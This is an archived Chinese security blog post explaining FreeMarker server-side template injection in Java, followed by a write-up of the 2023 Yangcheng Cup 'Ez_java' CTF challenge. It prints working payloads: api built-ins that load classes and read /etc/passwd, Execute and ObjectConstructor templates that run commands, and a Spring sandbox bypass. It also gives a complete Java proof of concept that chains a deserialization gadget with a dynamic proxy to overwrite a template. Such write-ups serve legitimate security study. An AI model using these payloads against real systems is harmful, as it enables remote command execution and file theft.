---
title: Java安全 - FreeMarker模版注入浅析
author: Zjacky
blog_name: Zjacky Blog
blog_url: https://zjackky.github.io/
source_url: https://zjackky.github.io/post/java-security-freemarker-template-injection-shallow-analysis-mqvp1.html
published_at: '2024-02-09'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- Zjacky
- Java安全
summary: ‍ 前言之前面试的时候问到一个很偏的问题，”请你说说Java的模版注入吧” 当时懵逼了一会儿答了FreeMarker和Thymeleaf以及Velocity，但是当时没有研究过只是知道有这三个玩意，今天刚好掏出半年前的题目来看下FreeMarker的模版注入吧
  ‍ ‍ FreeMarker‍ 什么是模版引擎就是前端有个...
license: 版权归原作者所有
content_hash: sha256:ace6a491534df03eda54d373a50b2118277c1ae3557073ca75e8f37f9d837887
---

> **原文标题**：Java安全 - FreeMarker模版注入浅析
> **作者 / 博客**：Zjacky（[Zjacky Blog](https://zjackky.github.io/)）
> **原文链接**：<https://zjackky.github.io/post/java-security-freemarker-template-injection-shallow-analysis-mqvp1.html>
> **发布日期**：2024-02-09 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

‍

# 前言

之前面试的时候问到一个很偏的问题，”请你说说Java的模版注入吧” 当时懵逼了一会儿答了FreeMarker和Thymeleaf以及Velocity，但是当时没有研究过只是知道有这三个玩意，今天刚好掏出半年前的题目来看下FreeMarker的模版注入吧

‍

‍

# FreeMarker

‍

### 什么是模版引擎

就是前端有个模板页面，然后通过”变量符/指令/插值”进行占位，后端查询回来的数据可以动态的向这些占位处填充实际数据

‍

### FreeMarker结构

- 文本
- 插值
- FTL标签
- 注释

​

### Freemarker配置

```xml
server.port=8888
# 模板后缀名
spring.freemarker.suffix=.ftl
# 文档类型
spring.freemarker.content-type=text/html
# 页面编码
spring.freemarker.charset=UTF-8
# 页面缓存
spring.freemarker.cache=false
# 模板路径
spring.freemarker.template-loader-path=classpath:/templates/
```

‍

### Freemarker模版

index.ftl

```xml
<!DOCTYPE html>
<html lang="zh">
<head>
<meta charset="UTF-8">
<title>Demo</title>
</head>
<body>
<table>
<tr>
<td>Zjacky</td>
</tr>
<tr>
<td>${username}</td>
<td>${password}</td>
</tr>
</table>
</body>
</html>
```

‍

### 内置函数危险使用

在模板引擎渲染模板时，如果模板中存在恶意代码，进而会在渲染时执行恶意代码。不同的模板触发漏洞的场景也不同

FreeMarker是存在api 和new的内建函数能够进行命令执行

‍

#### api

‍

api 函数必须在配置项 `api_builtin_enabled`​ 为 `true`​ 时才有效，而该配置在2.3.22*版本之后默认为 false

‍

我们可以通过 api 内建函数获取类的 classloader 然后加载恶意类，或者通过Class.getResource 的返回值来访问 URI 对象。 URI 对象包含 toURL 和 create 方法，我们通过这两个方法创建任意 URI ，然后用 toURL 访问任意URL

‍

```jsp
// 加载恶意类
<#assign classLoader=object?api.class.getClassLoader()>${classLoader.loadClass("Evil.class")}

// 读取任意文件
<#assign uri=object?api.class.getResource("/").toURI()>
  <#assign input=uri?api.create("file:///etc/passwd").toURL().openConnection()>
  <#assign is=input?api.getInputStream()>
  FILE:[<#list 0..999999999 as _>
      <#assign byte=is.read()>
      <#if byte == -1>
          <#break>
      </#if>
  ${byte}, </#list>]
```

‍

#### new

‍

主要是寻找实现了TemplateModel 接口的可利用类来进行实例化 。​`freemarker.template.utility`​ 包中存在三个符合条件的类，分别为

- Execute 类

```jsp
<#assign value="freemarker.template.utility.Execute"?new()>${value("calc.exe")}
```

‍

- ObjectConstructor类

```jsp
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>${value("java.lang.ProcessBuilder","calc.exe").start()}
```

‍

- JythonRuntime 类

```jsp
<#assign value="freemarker.template.utility.JythonRuntime"?new()>${value("calc.exe")}<@value>import os;os.system("calc.exe")</@value>//@value为自定义标签
```

‍

‍

下面通过一个题来理解下Java的SSTI

# 2023 - 羊城杯 - Ez_java​​

‍

考点：

1. Java动态代理
2. Java反序列化
3. Java - freemaker模板注入(绕过Spring沙箱)

‍

### 信息分析

打开依赖发现只有一个组件就是`freemaker`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546023.png)

​

‍

而且题目也给了一个目录里面存在`ftl`​文件，所以很容易想到就是打`freemaker`​模版注入，那么看看怎么上传`ftl`​文件

‍

这里再看下配置文件发现用了Spring的一个内置沙箱来防止模版注入

具体可以参考<https://www.cnblogs.com/escape-w/p/17326592.html>

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546315.png)

​

‍

先看文件目录

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546455.png)

​

‍

### 构造链

‍

可以看到有个upload类看下代码

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546596.png)

​

只能上传`.ftl`​文件，那就是想到覆盖`index.ftl`​文件了，往上看如何调用

于是找到`HtmlMap#get()`​方法，传`filename`​ `content`​属性

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546798.png)

​

在往上跟谁调用了get方法找到`HtmlInvocationHandler#invoke()`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546965.png)

​

这明显是一个代理类，存在invoke方法，在学习动态代理或者CC1的LazyMap的时候就知道这个`InvocationHandler`​就是动态代理的调用处理器，当使用代理对象的某个方法的 时候就会默认调用这个重写的`invoke`​方法，如下图

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546120.png)

​

然后看控制器

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546260.png)

​

发现`/templating`​触发`index.ftl`​

`/getflag`​ 直接裸字节流反序列化

‍

那么结合一下CC1的后半条链子，整条思路链就构造完毕了

```java
AnnotationInvocationHandler#readObject()->HtmlInvocationHandler#invoke()->HtmlMap#get()->HtmlUploadUtil#uploadfile()
```

‍

绕过沙箱的payload

```java
<#assign ac=springMacroRequestContext.webApplicationContext>
  <#assign fc=ac.getBean('freeMarkerConfiguration')>
    <#assign dcr=fc.getDefaultConfiguration().getNewBuiltinClassResolver()>
      <#assign VOID=fc.setNewBuiltinClassResolver(dcr)>${"freemarker.template.utility.Execute"?new()("id")}
```

‍

然后访问ssti templating?name=xxx即可打成功

最终EXP的思路为

1. 构造`htmlMap`​需要上传的属性`filename`​ 为`index.ftl`​ `content`​ 为恶意的SSTI payload
2. new一个`htmlMap`​的处理器包裹
3. CC1后半条链子，通过`AnnotationInvocationHandler`​触发动态代理的调用处理器

```java
package com.ycbjava;
import com.ycbjava.Utils.HtmlInvocationHandler;
import com.ycbjava.Utils.HtmlMap;
import java.io.*;
import java.lang.reflect.Constructor;
import java.lang.reflect.Proxy;
import java.util.Base64;
import java.lang.annotation.Target;
import java.util.Map;
public class YCBPoC {

    public static void main(String[] args) throws Exception {
        HtmlMap htmlMap = new HtmlMap();
        htmlMap.filename="index.ftl";
        htmlMap.content="<#assign ac=springMacroRequestContext.webApplicationContext>\n" +
                "  <#assign fc=ac.getBean('freeMarkerConfiguration')>\n" +
                "    <#assign dcr=fc.getDefaultConfiguration().getNewBuiltinClassResolver()>\n" +
                "      <#assign VOID=fc.setNewBuiltinClassResolver(dcr)>${\"freemarker.template.utility.Execute\"?new()(\"whoami\")}\n";
        HtmlInvocationHandler html = new HtmlInvocationHandler(htmlMap);
        Map proxy = (Map) Proxy.newProxyInstance(YCBPoC.class.getClassLoader(), new Class[] {Map.class}, html);
        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor a = c.getDeclaredConstructor(Class.class, Map.class);
        a.setAccessible(true);
        Object exp = a.newInstance(Target.class, proxy);
        System.out.println(serial(exp));
        deserial(serial(exp));

    }
    public static String serial(Object o) throws IOException, NoSuchFieldException {
        ByteArrayOutputStream stream = new ByteArrayOutputStream();
        ObjectOutputStream stream1 = new ObjectOutputStream(stream);
        stream1.writeObject(o);
        stream1.close();
        String base64String = Base64.getEncoder().encodeToString(stream.toByteArray());
        return base64String;

    }
    public static void deserial(String data) throws Exception {
        byte[] base64decodedBytes = Base64.getDecoder().decode(data);
        ByteArrayInputStream b = new ByteArrayInputStream(base64decodedBytes);
        ObjectInputStream o = new ObjectInputStream(b);
        o.readObject();
        o.close();
    }
}
```

然后将结果打入

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546417.png)

​

‍

然后去触发`index.ftl`​​即可执行命令

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402091546571.png)

​

‍
